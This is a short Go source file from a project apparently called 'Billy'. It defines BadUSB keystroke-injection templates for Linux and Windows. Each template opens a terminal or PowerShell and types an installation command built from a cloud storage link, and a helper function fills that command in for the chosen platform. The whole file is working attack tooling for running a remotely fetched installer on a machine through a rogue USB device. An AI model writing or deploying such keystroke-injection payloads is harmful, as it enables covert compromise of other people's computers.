package scripts

import (
	"Billy/domain/storage"
	"fmt"
)

var badUSB_script_linux = `ALT F2
DELAY 1000
STRING sh -c "xdg-terminal-exec||kgx||ptyxis||gnome-terminal||mate-terminal||xfce4-terminal||tilix||konsole||xterm"
DELAY 1000
ENTER
DELAY 1000
STRING %s
DELAY 2000
ENTER
`

var badUSB_script_windows = `GUI r
DELAY 500
STRING powershell
DELAY 500
ENTER
DELAY 750
STRING %s
DELAY 2000
ENTER
`

func GetBadUSBScript(storage storage.CloudStorage, link, platform string) string {
	installation_script := GetInstallationScript(storage, link, platform)

	badUSB_script := badUSB_script_linux
	if platform == "windows" {
		badUSB_script = badUSB_script_windows
	}

	return fmt.Sprintf(badUSB_script, installation_script)

}
